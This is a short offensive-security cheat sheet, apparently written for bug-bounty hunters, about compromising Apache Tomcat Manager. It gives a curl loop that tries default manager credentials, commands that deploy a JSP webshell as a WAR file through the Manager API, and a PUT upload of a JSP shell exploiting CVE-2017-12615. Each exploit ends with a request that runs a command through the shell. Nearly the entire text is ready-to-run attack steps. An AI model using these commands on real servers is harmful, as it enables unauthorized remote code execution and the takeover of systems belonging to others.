### Tomcat Manager — Weak Creds + WAR Deploy / PUT Write

**Fingerprint:** `Server: Apache-Coyote/1.1`, `JSESSIONID` cookie, `/manager/html` prompts Basic-Auth.

```bash
# Detection — default/weak manager creds (try the classic shortlist, throttle to respect rate limits)
for cred in tomcat:tomcat admin:admin tomcat:s3cret admin:tomcat manager:manager tomcat:admin; do
  curl -s -o /dev/null -w "$cred -> %{http_code}\n" -u "$cred" "https://target.com/manager/text/list"
done   # 200 = authenticated to Manager
```

**Exploit A (Critical, RCE) — deploy a JSP webshell WAR:**
```bash
# Build a minimal WAR with a cmd JSP, then deploy via the text API
curl -s -u USER:PASS -T shell.war "https://target.com/manager/text/deploy?path=/poc&update=true"
curl -s "https://target.com/poc/shell.jsp?cmd=id"
```

**Exploit B (Critical, RCE) — PUT JSP write, CVE-2017-12615 (Windows, `readonly=false`):**
```bash
curl -s -X PUT "https://target.com/poc.jsp/" --data-binary @shell.jsp   # trailing slash bypasses block
curl -s "https://target.com/poc.jsp?cmd=id"
```

> **Submittable:** authenticated Manager access (already High — it is admin of the app server) escalated to deployed-shell command output. **N/A:** Manager page reachable but every credential returns 401/403.

---

